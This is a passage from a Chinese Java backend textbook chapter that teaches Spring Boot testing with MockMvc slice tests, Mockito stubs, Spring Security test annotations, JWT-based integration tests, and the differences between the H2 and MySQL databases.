### 经不存在，旧代码直接编译失败。迁移方法很简单：把注解换成 @MockitoBean ，import 改为 org.springframework.test.context.bean.override.mockito.MockitoBean ，用法几乎不变。

## 49.10.3 完整示例：下单接口返回 201

### OrderControllerTest 是本章最主要的切片测试。先看类的声明，安全相关的部分在 49.12 节解释：

**src/test/java/com/example/minimall/controller/OrderControllerTest.java（节选）** **Java**

@WebMvcTest(OrderController.class) @Import({SecurityConfig.class, RestAuthenticationEntryPoint.class,

 RestAccessDeniedHandler.class, ErrorResponseWriter.class}) @ActiveProfiles("test")

class OrderControllerTest { private static final String ORDER\_JSON = """

 {"items":\[{"productId":16,"quantity":2},{"productId":5,"quantity":1}\], "remark":"工作日送货"}""";

 @Autowired MockMvc mockMvc;

 @MockitoBean OrderService orderService;

 @MockitoBean JwtService jwtService; _// SecurityConfig 创建 JWT 过滤器时需要它_

 @Test @WithMiniMallUser(id = 7, username = "grace")

 void create\_returns201AndLocation() throws Exception { given(orderService.createOrder(eq(7L), any(CreateOrderRequest.class)))

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 .willReturn(sampleOrder(OrderStatus.PENDING\_PAYMENT));

 mockMvc.perform(post("/api/orders") .contentType(MediaType.APPLICATION\_JSON)

 .content(ORDER\_JSON)) .andDo(print())

 .andExpect(status().isCreated()) .andExpect(header().string("Location", "/api/orders/1001")) .andExpect(jsonPath("$.orderNo").value("20260315083000700123456")) .andExpect(jsonPath("$.status").value("PENDING\_PAYMENT")) .andExpect(jsonPath("$.totalAmount").value(13257.00)) .andExpect(jsonPath("$.items.length()").value(2))

 .andExpect(jsonPath("$.items\[1\].subtotal").value(258.00)) .andExpect(jsonPath("$.createdAt").value("2026-03-15T08:30:00"));

 _// 用户 id 来自令牌；请求体被正确反序列化成 record 后交给 Service_ ArgumentCaptor\<CreateOrderRequest\> requestCaptor =

 ArgumentCaptor.forClass(CreateOrderRequest.class); then(orderService).should().createOrder(eq(7L), requestCaptor.capture()); assertThat(requestCaptor.getValue().items()).containsExactly( new OrderItemRequest(16L, 2), new OrderItemRequest(5L, 1)); assertThat(requestCaptor.getValue().remark()).isEqualTo("工作日送货"); }

 _// sampleOrder(...) 构造一个包含两条明细的 OrderResponse，略_ }

### 这个测试验证的是 Controller 的职责：路由到正确的方法、从安全上下文中取得用户 id、把 JSON 反序列化

### 成 CreateOrderRequest 、调用 Service、返回 201 和 Location 、把响应序列化成约定的 JSON（金额是数 字、时间是 ISO-8601 字符串）。它不验证金额怎么算——Service 是替身，响应内容是我们预设的，那是

### 49.8 节的工作。

最后三行用捕获器检查“交给 Service 的参数”，这是 Controller 测试中验证交互的合理场景：如果有人把 user.getId() 误写成请求体中的某个字段，或者 JSON 字段名映射错了，只有这个断言能发现。record 有 按值比较的 equals ，所以可以直接写 new OrderItemRequest(16L, 2) 作为期望值。 andDo(print()) 的输出（真实输出，节选：省略了值为空的若干项，长行做了折行和删减）：

MockHttpServletRequest: HTTP Method = POST

 Request URI = /api/orders Headers = \[Content-Type:"application/json;charset=UTF-8", Content-Length:"99"\] Body = {"items":\[{"productId":16,"quantity":2},{"productId":5,"quantity":1}\], "remark":"工作日送货"}

Handler: Type = com.example.minimall.controller.OrderController

 Method = com.example.minimall.controller.OrderController#create(SecurityUser, CreateOrderRequest)

Resolved Exception: Type = null

MockHttpServletResponse: Status = 201

 Headers = \[Location:"/api/orders/1001", Content-Type:"application/json", ...\] Body = {"id":1001,"orderNo":"20260315083000700123456","userId":7, "status":"PENDING\_PAYMENT","totalAmount":13257.00,"remark":"工作日送货","items":\[...\], "createdAt":"2026-03-15T08:30:00","paidAt":null,"cancelledAt":null}

 Redirected URL = /api/orders/1001

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

读这份输出有三个关注点： Handler 告诉你请求被哪个方法处理——如果是 null ，说明请求在到达 Controller 之前就被拦下了（49.12 节的调试训练正是靠它定位的）； Resolved Exception 显示被异常处理 器处理掉的异常； Body 是真实序列化出来的 JSON。最后一行的 Redirected URL 并不表示发生了重定向， MockMvc 只是把 Location 响应头显示在这里。

### 另外，切片测试默认在断言失败时自动打印同样的内容（ @AutoConfigureMockMvc 的 print 默认输出到控制 台， printOnlyOnFailure 默认为 true ），所以 andDo(print()) 只在调试时临时加上即可，常驻在测试中 会让日志很吵。

### 重要说明 MockMvcTester：AssertJ 风格的 MockMvc

第 31 章提到过，Spring Framework 6.2 新增了 MockMvcTester ，Spring Boot 3.4+ 会为切片测试自 动配置它，写法类似 assertThat(mvc.get().uri("/api/orders/{id}", 1001)).hasStatusOk() 。它和 MockMvc 底层相同，只是断言风格换成了 AssertJ。本书继续以经典的 MockMvc 为主，因为它在现 有项目和资料中最常见。

### 49.11 测试校验与异常处理 MUST KNOW

### 第 34、35 章建立了统一的错误响应：校验失败返回 400 和字段错误列表，业务异常按错误码映射状态码。 这些映射是前端和 API 文档依赖的契约（第 27 章），值得用切片测试逐项锁定。

### 400：字段错误。 请求体中商品 id 为 0、数量为 100，两个约束同时失败：

**OrderControllerTest.java（节选）** **Java**

@Test @WithMiniMallUser(id = 7)

void create\_returns400WithFieldErrors\_andNeverCallsService() throws Exception { mockMvc.perform(post("/api/orders")

 .contentType(MediaType.APPLICATION\_JSON) .content("""

 {"items":\[{"productId":0,"quantity":100}\]}""")) .andExpect(status().isBadRequest())

 .andExpect(jsonPath("$.code").value("VALIDATION\_FAILED")) .andExpect(jsonPath("$.errors.length()").value(2))

 .andExpect(jsonPath("$.errors\[?(@.field == 'items\[0\].productId')\].message") .value("商品 ID 必须是正数"))

 .andExpect(jsonPath("$.errors\[?(@.field == 'items\[0\].quantity')\].message") .value("单个商品最多购买 99 件"));

 then(orderService).shouldHaveNoInteractions(); _// 非法请求到不了 Service_ }

$.errors\[?(@.field == 'items\[0\].productId')\] 是 JsonPath 的**过滤表达式**：在 errors 数组中找出 field 等于指定值的元素。为什么不直接写 $.errors\[0\].message ？因为字段错误的顺序没有保证。笔者在 同一个测试中连续发送三次完全相同的非法请求（这次再加上一个超长的备注），三次得到的顺序并不相同 （真实输出，message 字段用 ... 省略）：

\>\>\> \[{"field":"items\[0\].quantity",...},{"field":"remark",...},{"field":"items\[0\].productId",...}\] \>\>\> \[{"field":"items\[0\].productId",...},{"field":"remark",...},{"field":"items\[0\].quantity",...}\] \>\>\> \[{"field":"items\[0\].productId",...},{"field":"remark",...},{"field":"items\[0\].quantity",...}\]

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

Bean Validation 把违反的约束收集在一个 Set 中，遍历顺序与哈希有关。依赖下标的断言今天能通过，换 一台机器、升级一次依赖就可能失败——这就是典型的**不稳定测试（Flaky Test）**。

最后一行 shouldHaveNoInteractions() 锁定了一个架构性质：格式不对的请求在 Web 层就被拦下，Service 一次都没被调用（第 32 章）。

**400：JSON 格式错误。** "quantity":"两件" 无法转换成整数，Jackson 抛出异常， GlobalExceptionHandler 把 HttpMessageNotReadableException 映射为 MALFORMED\_REQUEST 。顺便看一下断 言失败时的样子：如果误以为它是校验错误，写成 jsonPath("$.code").value("VALIDATION\_FAILED") ，失败 信息非常直接（真实输出，折行）：

java.lang.AssertionError: JSON path "$.code" expected:\<VALIDATION\_FAILED\> but was:\<MALFORMED\_REQUEST\>

**404 与 409：业务异常的错误体。** 让 Service 替身抛出业务异常，断言统一错误体的每个字段：

**OrderControllerTest.java（节选）** **Java** @Test

@WithMiniMallUser(id = 7) void get\_returns404WithErrorCode() throws Exception {

 given(orderService.getOrder(7L, 999L)) .willThrow(new BusinessException(ErrorCode.ORDER\_NOT\_FOUND,

 "订单不存在：id=999")); mockMvc.perform(get("/api/orders/999"))

 .andExpect(status().isNotFound()) .andExpect(jsonPath("$.status").value(404))

 .andExpect(jsonPath("$.code").value("ORDER\_NOT\_FOUND")) .andExpect(jsonPath("$.message").value("订单不存在：id=999"))

 .andExpect(jsonPath("$.path").value("/api/orders/999")) .andExpect(jsonPath("$.errors").isEmpty());

}

create\_returns409\_whenStockIsInsufficient 的写法相同：替身抛出 INSUFFICIENT\_STOCK ，断言 409 与错 误码。注意这里**测试的是映射，不是业务**——“什么时候库存不足”由 Service 单元测试负责，Controller 测试只关心“库存不足时，HTTP 层返回什么”。两层测试各司其职，任何一层出错都能被准确定位。

**常见错误** **用 MockMvc 断言 Spring Boot 的默认错误页** **错误写法**：某个异常没有被 @RestControllerAdvice 处理，期望 MockMvc 返回 Spring Boot 默认的 {"timestamp":...,"status":500,"error":...} ，于是断言 jsonPath("$.error") 。 **后果**：拿不到这个 JSON。第 31、34 章说过，Boot 的默认错误 JSON 由 /error 端点生成，是 Tomcat 把请求**转发**到 /error 的结果；MockMvc 不经过 Tomcat，不会发生这次转发。于是，交给 Spring MVC 默认解析器处理的异常（例如 ResponseStatusException ）只留下状态码，响应体是空 的，断言失败；完全没有人处理的异常则直接从 perform(...) 抛出（笔者实测为 ServletException: Request processing failed: java.lang.IllegalStateException: ... ），测试以异常结束，连状态码都 断言不到。

**正确写法**：所有希望前端看到的错误都在 GlobalExceptionHandler 中显式处理，然后断言自己的 ErrorResponse ；确实需要检查框架抛出的异常时，用 andReturn().getResolvedException() 断言异常 类型。需要验证真实的 /error 行为，就用 49.14.1 节的 RANDOM\_PORT 测试。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 用切片测试逐项检查错误映射，常常能发现处理器的遗漏。例如本章工程最初的 `GlobalExceptionHandler` 没 有处理路径参数类型不匹配， `GET /api/orders/abc` 抛出的 `MethodArgumentTypeMismatchException` 被兜底处 理器变成了 500——这本该是客户端错误。练习 49-10 会带你用测试发现并修复它。

### 49.12 测试安全 MUST KNOW

### 第 40–42 章已经为安全配置写过测试。本节从“测试方法论”的角度把它们串起来：安全规则本身就是被测 对象，测试必须用我们自己的 `SecurityConfig` ，并且每组安全测试都要包含“应该被拒绝”的用例。

### 49.12.1 spring-security-test 提供了什么

### `spring-security-test` （测试范围依赖，版本由 Spring Boot 管理）提供两类工具：

| **工具** | **例子** | **作用** |
| --- | --- | --- |
| 安全上下文注解 | `@WithMockUser` 、 `@WithUserDetails` 、`@WithAnonymousUser` 、 `@WithSecurityContext` | 测试方法执行前，把一个认证信息放进测试用的安全上下文 |
| MockMvc 请求后处理器 | `user(...)` 、 `authentication(...)` 、 `csrf()` 、`httpBasic(...)` 、 `jwt()` | 只为某一个请求设置认证信息或 CSRF令牌 |

### 深入原理 测试中的“当前用户”从哪里来

### `@WithMockUser` 这类注解由 `WithSecurityContextTestExecutionListener` 处理：测试方法执行前，它按

### 注解创建一个 `SecurityContext` ，放进 `TestSecurityContextHolder` 。Spring Boot 的 `MockMvcSecurityConfiguration` 则给 MockMvc 加了一个默认的请求后处理器

### `testSecurityContext()` ，让每个请求在进入过滤器链时都能取到这个测试上下文——无论

### `SecurityConfig` 是不是 STATELESS。

### 请求随后照常经过整条过滤器链：我们的 `JwtAuthenticationFilter` 发现没有 `Authorization` 头，直接

### 放行；授权过滤器用测试上下文中的 authorities 判断 `hasRole("USER")` ；Controller 的 `@AuthenticationPrincipal` 也从同一个上下文中取 principal。所以注解只是跳过了认证（令牌解析、 密码比对），授权规则仍然是真实执行的。

### 49.12.2 在 @WebMvcTest 中加载或排除安全配置

### 49.9.2 节说过， `@WebMvcTest` 不扫描普通的 `@Configuration` 类。对安全配置来说，这意味着有三种截然不

### 同的局面，笔者逐一实测了结果：

| **做法** | **实测结果** | **适用场景** |
| --- | --- | --- |
| 什么都不做 | Boot 的默认安全配置生效：匿名 GET 得到 401，带`@WithMockUser` 的 POST 得到 403（CSRF），带`@WithMockUser` 的 GET 得到 500 | 不要这样做：测的不是你的规则 |
| `@Import` 自己的 `SecurityConfig`及其依赖的入口点、处理器，`@MockitoBean JwtService` | 真实规则生效：401、403 返回我们的 JSON 错误体 | **推荐**：Controller 测试的默认做法 |

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

| **做法** | **实测结果** | **适用场景** |
| --- | --- | --- |
| @AutoConfigureMockMvc(addFilters = false) | MockMvc 不添加任何过滤器：有 @WithMiniMallUser时 200，没有用户时 500 | 只想测 MVC 映射与JSON，且确实不关心安全 |

### OrderControllerTest 采用第二种做法：

**Java**

@WebMvcTest(OrderController.class) @Import({SecurityConfig.class, RestAuthenticationEntryPoint.class,

 RestAccessDeniedHandler.class, ErrorResponseWriter.class}) @ActiveProfiles("test")

class OrderControllerTest { @MockitoBean OrderService orderService;

 @MockitoBean JwtService jwtService; _// SecurityConfig 创建 JWT 过滤器时需要它_ _// ..._

}

### SecurityConfig 的 securityFilterChain 方法需要 JwtService 、 RestAuthenticationEntryPoint 和

RestAccessDeniedHandler 三个参数；后两者是 @Component ，不在切片的扫描范围内，所以一起 @Import ， 入口点又依赖 ErrorResponseWriter ，也要导入。 JwtService 依赖密钥配置，在 Web 层测试中用替身代替 最合适。 SecurityConfig 上的 @EnableConfigurationProperties 会一并注册 JwtProperties ， @ActiveProfiles("test") 让它读取测试配置中的值，测试不依赖机器上的环境变量。 第三种做法 addFilters = false 看似省事，代价是整条过滤器链都消失了：授权规则不执行，自己写的 traceId 过滤器（第 36 章）也不执行，没有用户时 @AuthenticationPrincipal 得到 null ，Controller 抛出 空指针，被兜底处理器变成 500。它只适合“完全与安全无关”的 Controller。

### 调试训练 MockMvc 测试全部 401/403

### 现象（Symptom）：项目引入 Spring Security 之后，新同事为 OrderController 写了一个切片测 试，三个用例全部失败，可是用 Postman 带令牌调用接口一切正常。

**Java**

@WebMvcTest(OrderController.class) _// 没有 @Import 安全配置_ class DefaultSecuritySliceTest {

 @Autowired MockMvc mockMvc; @MockitoBean OrderService orderService;

 @Test void getWithoutUser() { _/\* GET /api/orders/1001，期望 200 \*/_ } @Test @WithMockUser void postWithMockUser() { _/\* POST /api/orders，期望 201 \*/_ } @Test @WithMockUser void getWithMockUser() { _/\* GET /api/orders/1001，期望 200 \*/_ } }

### 错误信息（Error Message）：

\[ERROR\] DefaultSecuritySliceTest.getWithMockUser:48 Status expected:\<200\> but was:\<500\> \[ERROR\] DefaultSecuritySliceTest.getWithoutUser:32 Status expected:\<200\> but was:\<401\> \[ERROR\] DefaultSecuritySliceTest.postWithMockUser:41 Status expected:\<201\> but was:\<403\>

### POST 请求的 print() 输出（节选）：

 Session Attrs = {org.springframework.security.web.csrf.HttpSessionCsrfTokenRepository .CSRF\_TOKEN=..., SPRING\_SECURITY\_CONTEXT=...}

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试 Handler:

 Type = null MockHttpServletResponse:

 Status = 403 Error message = Forbidden

 Body =

第三个用例的日志中还有： java.lang.NullPointerException: Cannot invoke "com.example.minimall.security.SecurityUser.getId()" because "user" is null 。 **可能原因（Possible Causes）**：1. 测试上下文中生效的不是我们的安全配置；2. 请求没有携带用户；

3. CSRF 保护拦截了 POST；4. 测试用户的 principal 类型与 Controller 期望的不一致。 **排查过程（Investigation）**：1. Handler: Type = null ：请求根本没到 Controller，是被过滤器拦下 的；2. 401、403 的响应体都是空的，而我们的 RestAuthenticationEntryPoint 总是输出 JSON，说明 处理请求的不是我们的配置；3. Session Attrs 中出现了 HttpSessionCsrfTokenRepository 和 SPRING\_SECURITY\_CONTEXT ——我们的配置是无状态的、关闭了 CSRF，这只可能是 Spring Boot 的默 认配置；4. 第三个用例确实通过了授权，但 @WithMockUser 放入的 principal 是框架的 User 类型， @AuthenticationPrincipal SecurityUser user 拿到 null （第 40 章的调试训练遇到过同一个问题）。 **根本原因（Root Cause）**： @WebMvcTest 不加载 @Configuration 类， SecurityConfig 不在上下文 中，Spring Boot 的默认安全配置接管了一切：所有请求都要认证、基于 Session、开启 CSRF。测试测 的是一套生产环境根本不存在的规则。

**修复（Fix）**：导入我们的安全配置，并使用与生产一致的 principal：

**Java**

@WebMvcTest(OrderController.class) @Import({SecurityConfig.class, RestAuthenticationEntryPoint.class,

 RestAccessDeniedHandler.class, ErrorResponseWriter.class}) @ActiveProfiles("test")

class OrderControllerTest { @MockitoBean OrderService orderService;

 @MockitoBean JwtService jwtService; _// 需要用户 id 的用例使用 @WithMiniMallUser(id = 7)_

}

**预防（Prevention）**：不要用 .with(csrf()) 去“修好”这类测试——那是在迁就一套你并不使用的 配置。安全测试类至少包含一个 401 用例和一个 403 用例，并断言错误体中的 code ：它们一旦变成空 响应体，就说明配置没有生效。

**调试训练** **@WebMvcTest 找不到 Filter 依赖的 Bean** **现象（Symptom）**：另一个团队的项目照着网上的教程把 JWT 过滤器写成了 @Component ， SecurityConfig 改为注入它。从此所有 @WebMvcTest 都在启动阶段失败。

**Java**

@Component _// 网上常见的写法_ public class JwtAuthenticationFilter extends OncePerRequestFilter {

 public JwtAuthenticationFilter(JwtService jwtService, RestAuthenticationEntryPoint authenticationEntryPoint) { _// ..._

 } }

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**错误信息（Error Message）**：

\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\* APPLICATION FAILED TO START

\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\* Description:

Parameter 0 of constructor in com.example.minimall.security.JwtAuthenticationFilter required a bean of type 'com.example.minimall.security.JwtService' that could not be found.

Action: Consider defining a bean of type 'com.example.minimall.security.JwtService' in your configuration.

**可能原因（Possible Causes）**：1. 切片扫描进来的某个组件依赖了切片之外的 Bean；2. 缺少 @MockitoBean ；3. 组件扫描路径或主类位置不对。

**排查过程（Investigation）**：1. 失败发生在上下文启动阶段，与测试方法无关，所有用例同时失败；2. 报错指明是 JwtAuthenticationFilter 的构造器参数 0；3. 回忆 49.9.2 节： Filter 类型会被 @WebMvcTest 扫描，而 JwtService 是 @Service ，会被排除。补上 @MockitoBean JwtService 后，笔 者看到了下一个错误： Parameter 1 of constructor in ...JwtAuthenticationFilter required a bean of type '...RestAuthenticationEntryPoint' that could not be found. ——依赖链上的每一环都会依 次暴露出来。

**根本原因（Root Cause）**：过滤器成了 @Component ，就成了切片的一部分，但它的依赖不是。这个写 法还有第二个问题：Spring Boot 会把任何 Filter 类型的 Bean 再注册成一个普通的 Servlet 过滤 器，同一个对象同时出现在安全链内外； OncePerRequestFilter 保证每个请求只真正执行一次，可一旦 外面那次排在安全链之前，它写入的认证信息就会被安全链覆盖（第 41 章 41.10.3 节）。 **修复（Fix）**：首选第 41 章的写法——过滤器不是 Bean，在 SecurityConfig 中 new 出来，切片测试 按 49.12.2 节导入配置。如果暂时不能改生产代码，就在测试中补全依赖：

**Java**

@MockitoBean JwtService jwtService; _// 并在 @Import 中加入 RestAuthenticationEntryPoint、ErrorResponseWriter 等_

笔者验证过，这样修改后切片测试能够启动，匿名请求得到我们自己的 401 JSON。 **预防（Prevention）**：看到“required a bean of type ... that could not be found”，先判断缺的 Bean 属于哪一层：Web 层的组件用 @Import ，Service、Mapper 等下层依赖用 @MockitoBean 。如果 一个切片测试需要补十几个 Bean 才能启动，说明组件之间的依赖关系有问题，或者这个测试本该是 @SpringBootTest 。

### 49.12.3 @WithMockUser、自定义注解与 user()

OrderController 通过 @AuthenticationPrincipal SecurityUser user 取得当前用户的 id。根据测试需要 “到达 Controller”的程度，选择不同的工具：

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

| **工具** | **principal 类型** | **适合的用例** |
| --- | --- | --- |
| @WithMockUser(roles = "MERCHANT") | 框架的 User | **只测授权规则**：请求在过滤器链就被拒绝，到不了 Controller |
| @WithMiniMallUser(id = 7) （第 42 章的自定义注解） | SecurityUser ，带 id | 需要进入 Controller、使用用户 id 的用例 |
| .with(user(securityUser)) | 传入的任意 UserDetails | 同一个测试类中各请求的用户不同 |
| @WithUserDetails("alice") | 由容器中的UserDetailsService 加载 | 有用户名密码登录的项目（第 40 章） |

### @WithMiniMallUser 用 @WithSecurityContext 指定一个工厂类，按注解属性构造与

### JwtAuthenticationFilter 结构完全相同的认证信息：

**src/test/java/com/example/minimall/support/WithMiniMallUserSecurityContextFactory.java（节选）** **Java**

public SecurityContext createSecurityContext(WithMiniMallUser annotation) { List\<GrantedAuthority\> authorities = Arrays.stream(annotation.roles()) .map(role -\> (GrantedAuthority) new SimpleGrantedAuthority("ROLE\_" + role)) .toList();

 SecurityUser principal = new SecurityUser(annotation.id(), annotation.username(), authorities);

 SecurityContext context = SecurityContextHolder.createEmptyContext(); context.setAuthentication(UsernamePasswordAuthenticationToken.authenticated( principal, null, authorities));

 return context; }

| OrderControllerTest |  中三种工具各有用武之地： |
| --- | --- |
| **OrderControllerTest.java（节选）** | **Java** |
| @Test |  |
| void anonymous\_gets401() throws |  Exception { |

 mockMvc.perform(get("/api/orders/1001")) .andExpect(status().isUnauthorized())

 .andExpect(header().string("WWW-Authenticate", "Bearer")) .andExpect(jsonPath("$.code").value("UNAUTHORIZED")); then(orderService).shouldHaveNoInteractions();

}

@Test @WithMockUser(roles = "MERCHANT") _// 只测授权规则：请求到不了 Controller，@WithMockUser 足够_ void merchantWithoutUserRole\_gets403() throws Exception {

 mockMvc.perform(get("/api/orders/1001")) .andExpect(status().isForbidden())

 .andExpect(jsonPath("$.code").value("FORBIDDEN")); }

@Test void userPostProcessor\_putsSecurityUserIntoContext() throws Exception { SecurityUser grace = new SecurityUser(7L, "grace",

 List.of(new SimpleGrantedAuthority("ROLE\_USER"))); given(orderService.cancelOrder(7L, 16L)).willThrow(new BusinessException( ErrorCode.ORDER\_CANNOT\_CANCEL, "订单状态为 PAID，不能取消：id=16"));

 mockMvc.perform(post("/api/orders/16/cancel").with(user(grace))) .andExpect(status().isConflict())

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 .andExpect(jsonPath("$.code").value("ORDER\_CANNOT\_CANCEL")); }

### 还有一个用例值得单独看：让请求带上 Bearer 令牌，经过真实的 JwtAuthenticationFilter ，只把 JwtService 换成替身。

**OrderControllerTest.java（节选）** **Java**

@Test void bearerToken\_goesThroughRealFilter() throws Exception {

 given(jwtService.parseAccessToken("good-token")) .willReturn(new AccessTokenClaims(7L, "grace", List.of("USER")));

 given(jwtService.parseAccessToken("old-token")) .willThrow(new ExpiredJwtException(null, null, "JWT expired"));

 given(orderService.getOrder(7L, 1001L)).willReturn(sampleOrder(OrderStatus.PAID));

 mockMvc.perform(get("/api/orders/1001") .header("Authorization", "Bearer good-token"))

 .andExpect(status().isOk()) .andExpect(jsonPath("$.status").value("PAID"));

 mockMvc.perform(get("/api/orders/1001") .header("Authorization", "Bearer old-token"))

 .andExpect(status().isUnauthorized()) .andExpect(jsonPath("$.code").value("TOKEN\_EXPIRED"));

}

### 它在毫秒级的切片测试中验证了过滤器的两条分支：令牌有效时把声明转换成 ROLE\_USER 并放行；令牌过期

### 时交给入口点，返回 TOKEN\_EXPIRED 。令牌的签名与解析是 JwtService 自己的职责，留给下面的集成测试和 第 41 章的 JwtServiceTest 。

这个安全测试要验证什么

| 只验证授权规则 | 需要进入 Controller |  | 签发、解析、授权、归属 |
| ---: | --- | --- | --- |
|  |  | 过滤器怎样处理令牌 |  |
| 401 和 403 | 并使用当前用户 id |  | 整条链路 |

| WebMvcTest 加 Import 安全配 |  | WebMvcTest 中 MockitoBean  |  |
| --- | --- | --- | --- |
|  | WithMiniMallUser |  | SpringBootTest 加真实签发的  |
| 置 |  | JwtService |  |
|  | 或 with user |  | JWT |
| 匿名请求或 WithMockUser |  | 请求携带 Bearer 头 |  |

## 49.12.4 携带真实 JWT 的集成测试

切片测试中的 JwtService 是替身，它证明不了“签出来的令牌能被正确解析”“过期和伪造的令牌被拒绝” “别人的订单返回 404”。 JwtSecurityIntegrationTest 启动完整上下文，用应用自己的 JwtService 签发 令牌，请求经过真实的过滤器、授权规则、Controller、Service、MyBatis 和 H2 中的种子数据，**什么都不** **mock**：

**src/test/java/com/example/minimall/security/JwtSecurityIntegrationTest.java（节选）** **Java**

@SpringBootTest @AutoConfigureMockMvc

@ActiveProfiles("test") class JwtSecurityIntegrationTest {

 @Autowired MockMvc mockMvc; @Autowired JwtService jwtService;

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 @Autowired JwtProperties jwtProperties;

 @Test void otherUser\_gets404NotFound() throws Exception {

 String token = jwtService.createAccessToken(7L, "grace", List.of("USER"));

 mockMvc.perform(get("/api/orders/19").header("Authorization", "Bearer " + token)) .andExpect(status().isNotFound())

 .andExpect(jsonPath("$.code").value("ORDER\_NOT\_FOUND")); }

 @Test void expiredToken\_gets401TokenExpired() throws Exception {

 _// 用“一小时前”的时钟签发：有效期 15 分钟，早已过期——注入 Clock 的又一个好处_ JwtService pastIssuer = new JwtService(jwtProperties,

 Clock.offset(Clock.systemUTC(), Duration.ofHours(-1))); String token = pastIssuer.createAccessToken(2L, "bob", List.of("USER"));

 mockMvc.perform(get("/api/orders/19").header("Authorization", "Bearer " + token)) .andExpect(status().isUnauthorized())

 .andExpect(jsonPath("$.code").value("TOKEN\_EXPIRED")); }

 _// ownerWithValidToken\_gets200、tokenSignedWithAnotherKey\_gets401TokenInvalid、_ _// merchantOnlyToken\_gets403 略_

}

### 种子数据中 19 号订单属于 bob（id 2），grace（id 7）用自己的有效令牌访问，得到的是 404 而不是 403

### ——第 42 章的资源归属规则“不暴露别人订单的存在”在真实链路上得到了验证。过期令牌的构造方式值得 记住： JwtService 从构造器接收 Clock ，测试用 Clock.offset 造一个“一小时前”的签发者，不需要 Thread.sleep ，也不需要修改有效期配置。

### 这类测试用的是 MockMvc 而不是真实端口，所以比 RANDOM\_PORT 快，且测试方法与请求在同一线程中执 行。练习 49-11 的参考答案 OrderAccessMatrixTest 用参数化测试把“身份 × 接口 → 期望状态码”写成一 张表（第 42 章权限矩阵的思路），7 行用例复用同一个上下文，总共只用了 0.3 秒左右。

### 警告 测试密钥只能是测试密钥

application-test.yml 中的 minimall.jwt.secret 是专门为自动化测试生成的随机值，只能出现在测试 资源中，绝不能与任何真实环境共用；生产密钥只从环境变量 JWT\_SECRET 读取（第 41 章）。反过来也 一样：不要为了让测试通过而在测试中读取开发者机器上的真实密钥。本章工程的测试完全不依赖环境 变量，在任何机器上的结果都相同。

## 49.12.5 资源服务器项目：jwt() 请求后处理器 SHOULD KNOW

很多项目不自己写 JWT 过滤器，而是使用 Spring Security 的 **OAuth2 资源服务器**（ spring-boot-starter- oauth2-resource-server ，配置 http.oauth2ResourceServer(o -\> o.jwt(...)) ），令牌由认证服务器签发。 这类项目的切片测试可以用 SecurityMockMvcRequestPostProcessors.jwt() ：它直接构造一个已认证的 JwtAuthenticationToken ，跳过令牌解码。笔者在一个最小的资源服务器工程中验证了下面的写法（3 个用例 全部通过）：

**Java**

mockMvc.perform(get("/api/orders/1001") .with(jwt().jwt(j -\> j.subject("7"))

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试 .authorities(new SimpleGrantedAuthority("ROLE\_USER"))))

 .andExpect(status().isOk()) .andExpect(jsonPath("$.userId").value("7"));

mockMvc.perform(get("/api/orders/1001").with(jwt())) _// 默认没有 ROLE\_USER_ .andExpect(status().isForbidden());

MiniMall 使用第 41 章自己编写的 JwtAuthenticationFilter ，不经过资源服务器的认证流程，所以 jwt() 对它不起作用；与之等价的工具就是本节的 @WithMiniMallUser 、 user(...) 和真实签发的令牌。

### 49.13 集成测试与数据库：H2 与 Testcontainers SHOULD KNOW

Mapper 的 SQL、事务的回滚、唯一约束的冲突，只有真正执行 SQL 才能验证。问题是：测试连接哪个数据 库？

### 49.13.1 H2 的位置与局限

本章工程的数据库测试默认使用 **H2** 内存数据库的 MySQL 兼容模式，测试配置如下：

**src/test/resources/application-test.yml（节选）** **YAML** spring:

 datasource: url: ${TEST\_DB\_URL:jdbc:h2:mem:minimall;MODE=MySQL;DATABASE\_TO\_LOWER=TRUE;DB\_CLOSE\_DELAY=-1} username: ${TEST\_DB\_USERNAME:sa}

 password: ${TEST\_DB\_PASSWORD:} sql:

 init: mode: always

 schema-locations: classpath:db/minimall-seed.sql

H2 的优点很实在：不需要安装、随测试进程启动和销毁、速度快，第 20 章的种子脚本能原样导入。 @MybatisTest 测试类加上 @AutoConfigureTestDatabase(replace = Replace.NONE) 和 @ActiveProfiles("test") ，就会使用这里配置的数据源（第 33 章介绍过 Replace.NONE 的作用）。 但 MySQL 兼容模式**不等于 MySQL**。笔者写了一个探测测试，在 H2 和本机的 MySQL 8.4 上各运行一次 （真实结果）：

| **检查项** | **H2（** **MODE=MySQL** **）** | **MySQL 8.4** |
| --- | --- | --- |
| searchByName("java") （ LIKE '%java%' ） | \[\] | \[Java 编程入门\] |
| SELECT 'alice' = 'ALICE' | false | 1 |
| 向 DATETIME 列写入 08:30:00.700 后读回 | 2026-03-15T08:30:00.700 | 2026-03-15T08:30:01 |

前两行的原因相同：MySQL 8.4 的默认排序规则 utf8mb4\_0900\_ai\_ci 中的 ci 表示不区分大小写（Case Insensitive），H2 的字符串比较默认区分大小写，兼容模式并不改变这一点。第三行更隐蔽：MySQL 的 DATETIME 不带小数秒时，会把 .700 秒**四舍五入**到下一秒；H2 则原样保存了毫秒。

第三行正是第 39 章在 OrderService 中把时间截断到秒的原因。设想没有截断：接口返回的 createdAt 是 08:30:00.700，库里保存的却是 08:30:01，前端再查一次，下单时间“变了”。在 H2 上，读回的值与写入 的值完全一致，这个问题永远不会暴露。**H2 让测试通过，不等于代码在 MySQL 上正确。**

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

